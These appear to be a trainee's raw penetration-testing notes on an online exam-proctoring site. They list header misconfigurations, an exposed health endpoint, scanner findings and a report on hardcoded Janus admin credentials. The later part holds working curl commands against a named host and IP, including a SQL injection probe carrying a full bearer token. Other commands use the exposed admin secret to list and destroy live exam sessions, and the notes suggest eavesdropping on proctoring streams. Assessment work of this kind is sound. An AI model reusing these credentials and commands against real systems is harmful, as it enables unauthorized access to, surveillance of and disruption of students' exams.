Given Link - https://assessments.edusphere.in/login

1. went to https://edusphere.in/ 
   the site looks its work on progress 
2. Got the ip address  43.204.5.92

### HTTP Security Headers

| Header                               | Status  | Risk / Recommendation                                                                             |
| ------------------------------------ | ------- | ------------------------------------------------------------------------------------------------- |
| **X-Frame-Options**                  | Missing | Could allow clickjacking attacks. Recommend setting `DENY` or `SAMEORIGIN`.                       |
| **Strict-Transport-Security (HSTS)** | Missing | Without HSTS, users could be downgraded to HTTP. Recommend enabling with long max-age.            |
| **X-Content-Type-Options**           | Missing | Could allow MIME type sniffing. Recommend `nosniff`.                                              |
| **Content-Encoding = deflate**       | Present | May make server partially susceptible to BREACH attacks. Consider reviewing compression settings. |



---

sensitive information disclosure 

url = view-source:https://assessments.edusphere.in/dashboard

got this 
{"appType":"GATEWAY","server":"UP","db":"UP","acceptingEvents":"TRUE","routingEvents":"TRUE","mode":"NORMAL","backendConfigMode":"API","lastSync":"2025-09-22T13:36:46Z","pulsar":"UP","dependencies":[{"name":"backendConfig","ready":true},{"name":"transformerFeatures","ready":true},{"name":"botDetector","ready":true},{"name":"eventsProducerCreated","ready":true},{"name":"procErrProducerCreated","ready":true}]}

|Key / Section|Meaning|
|---|---|
|**appType:** `"GATEWAY"`|This node is the **API gateway** (the front door that routes requests to micro-services).|
|**server:** `"UP"`|The gateway process itself is running.|
|**db:** `"UP"`|The database connection is healthy and reachable.|
|**acceptingEvents:** `"TRUE"`|It’s currently able to receive inbound event messages.|
|**routingEvents:** `"TRUE"`|It’s actively forwarding (routing) those events downstream.|
|**mode:** `"NORMAL"`|No maintenance or degraded mode; normal operation.|
|**backendConfigMode:** `"API"`|Configuration is coming from the backend API (not from a local file, etc.).|
|**lastSync:** `"2025-09-22T13:36:46Z"`|The last time the gateway successfully synced its configuration—here, a UTC timestamp.|
|**pulsar:** `"UP"`|Connection to **Apache Pulsar** (a message-queue/streaming system) is healthy.|
|**dependencies:** _array_|Lists other internal components and their status:|
|• **backendConfig**|Service that provides runtime config.|
|• **transformerFeatures**|Likely a module that transforms or enriches event data.|
|• **botDetector**|Anti-bot detection module.|
|• **eventsProducerCreated**|Producer that publishes normal events to Pulsar/Kafka/etc.|
|• **procErrProducerCreated**|Producer that sends processing-error events.|
|All show `"ready": true`, meaning each dependency is initialized and running.||

### What you’ve got

- A **status/health-check endpoint output** showing that every major subsystem—database, event routing, messaging queue (Pulsar), and various internal services—is **online and functioning normally**.
    
- The timestamp (`lastSync`) can help ops teams confirm when the gateway last reloaded or fetched configuration.
    

From a security or VAPT perspective, this endpoint reveals **environment and service details** (names of internal modules, confirmation of Pulsar usage, etc.).  
That information can be useful for system administrators and for you when writing your assessment report: it’s an **information-disclosure finding** (sensitive operational details exposed to anyone who can reach this URL).



---


NetRange:       104.16.0.0 - 104.31.255.255
CIDR:           104.16.0.0/12
NetName:        CLOUDFLARENET
NetHandle:      NET-104-16-0-0-1
Parent:         NET104 (NET-104-0-0-0-0)
NetType:        Direct Allocation
OriginAS:       
Organization:   Cloudflare, Inc. (CLOUD14)
RegDate:        2014-03-28
Updated:        2024-09-04
Comment:        All Cloudflare abuse reporting can be done via https://www.cloudflare.com/abuse
Comment:        Geofeed: https://api.cloudflare.com/local-ip-ranges.csv
Ref:            https://rdap.arin.net/registry/ip/104.16.0.0


NetRange:       205.254.160.0 - 205.254.191.255
CIDR:           205.254.160.0/19
NetName:        COGENT-205-254-160-19
NetHandle:      NET-205-254-160-0-1
Parent:         NET205 (NET-205-0-0-0-0)
NetType:        Direct Allocation
OriginAS:       
Organization:   AGIS (AGIS)
RegDate:        1995-05-12
Updated:        2011-05-27
Comment:        This block is non-portable
Ref:            https://rdap.arin.net/registry/ip/205.254.160.0


NetRange:       172.253.0.0 - 172.253.255.255
CIDR:           172.253.0.0/16
NetName:        GOOGLE
NetHandle:      NET-172-253-0-0-1
Parent:         NET172 (NET-172-0-0-0-0)
NetType:        Direct Allocation
OriginAS:       
Organization:   Google LLC (GOGL)
RegDate:        2013-04-04
Updated:        2013-04-04
Ref:            https://rdap.arin.net/registry/ip/172.253.0.0



Good Evening, 
Introduction- Ayush Jha (Trainee)
Activity for the day:-
1. Web application testing "assessments.edusphere.in".
   - Recon
   - Information Gathering 
   - HTTP headers misconfiguration 
   - Understanding the functionality 
Project Manager:  Kiran Sir 
Reporting Manager: Biswajeet Sir




[sourceleaks] [http] [medium] https://assessments.edusphere.in/results/

[some-PIIs] [http] [medium] https://assessments.edusphere.in/results [""]

[tongda_sqli2022] [http] [high] https://assessments.edusphere.in/results/general/management_center/portal/oa_engine/engine_manage_bulletin_number/query.php

[CVE-2019-19985] [http] [medium] https://assessments.edusphere.in/results/wp-admin/admin.php?page=download_report&report=users&status=all

# Test basic SQL injection
curl -k -H "Authorization: Bearer eyJhbGciOiJIUzM4NCJ9.eyJuYW1lIjoiYXNfcmVzdWx0MSIsImlkIjoiNGZlYmM2NzItNDAzZi00NzEyLWIyZDAtMjNjM2JhNTZjYTliIiwiZW1haWwiOiJhc19yZXN1bHQxQHVwZ3JhZC5jb20iLCJ1c2VybmFtZSI6ImFzX3Jlc3VsdDEiLCJyb2xlcyI6WyJST0xFX1JFU1VMVCJdLCJzdWIiOiJhc19yZXN1bHQxIiwiaWF0IjoxNzU4NjM0NTkwLCJleHAiOjE3NjM4MTg1OTB9.5nOQLm451kUjLnCtJw1P5egn7nwYQqTMiwYKmanEiFVFttgjomIpzYtqPxczGBIq" \
"https://assessments.edusphere.in/results/general/management_center/portal/oa_engine/engine_manage_bulletin_number/query.php?bulletin_number=1'"




http://65.1.154.29:7088/admin 
for noSQL


# 🔴 **CRITICAL SECURITY FINDINGS - VAPT ANALYSIS**

## **📊 SEVERITY ASSESSMENT: CRITICAL (CVSS 9.8+)**

## **🔍 WHAT YOU FOUND:**

### **1. Hardcoded Janus Admin Credentials**

javascript

admin_secret:"janusoverlord"

- **Critical vulnerability** - Full administrative access to WebRTC infrastructure
    

### **2. Internal Infrastructure Exposure**

javascript

fetch("http://65.1.154.29:7088/admin"

- Internal server IP and port exposed
    
- Direct database/internal service access patterns
    

### **3. Business Logic Flaws**

- Session limit bypass logic (`<= 600` sessions)
    
- Proctor/user role manipulation opportunities
    
- Room joining without proper validation

---

# **ACTIVE SESSION DISCOVERED**
curl -X POST http://65.1.154.29:7088/admin -H "Content-Type: application/json" -d '{"janus":"list_sessions","transaction":"abc123","admin_secret":"janusoverlord"}'
{
   "janus": "success",
   "transaction": "abc123",
   "sessions": [
      5331514961762402
   ]
}                   

VULNERABILITY DESCRIPTION:
-------------------------
Hardcoded Janus admin credentials exposed in client-side JavaScript,
providing full administrative access to WebRTC infrastructure supporting
online exam proctoring system.

TECHNICAL EVIDENCE:
------------------
✅ Admin API Access Confirmed:
   curl -X POST http://65.1.154.29:7088/admin \
     -d '{"janus":"list_sessions","admin_secret":"janusoverlord"}'

✅ Response Confirmed Active Session:
   {
     "janus": "success",
     "sessions": [5331514961762402]  # ACTIVE EXAM SESSION
   }

EXPOSED CREDENTIALS:
-------------------
- Admin Secret: janusoverlord
- Endpoint: http://65.1.154.29:7088/admin
- Port: 7088 (Janus Admin API)

DEMONSTRATED ATTACK VECTORS:
---------------------------
1. SESSION ENUMERATION:
  `` curl -X POST http://65.1.154.29:7088/admin \
     -d '{"janus":"list_sessions","admin_secret":"janusoverlord"}'````
     
     
response 
curl -X POST http://65.1.154.29:7088/admin -H "Content-Type: application/json" -d '{"janus":"list_sessions","transaction":"abc123","admin_secret":"janusoverlord"}'
{
   "janus": "success",
   "transaction": "abc123",
   "sessions": [
      5354144171464575
   ]
}



2. SESSION TERMINATION:
   `curl -X POST http://65.1.154.29:7088/admin \
     -d '{"janus":"destroy_session","admin_secret":"janusoverlord","session_id":5331514961762402}'``

3. REAL-TIME MONITORING:
   - Eavesdrop on video/audio streams
   - Join proctoring sessions unnoticed
   - Monitor student exam activity

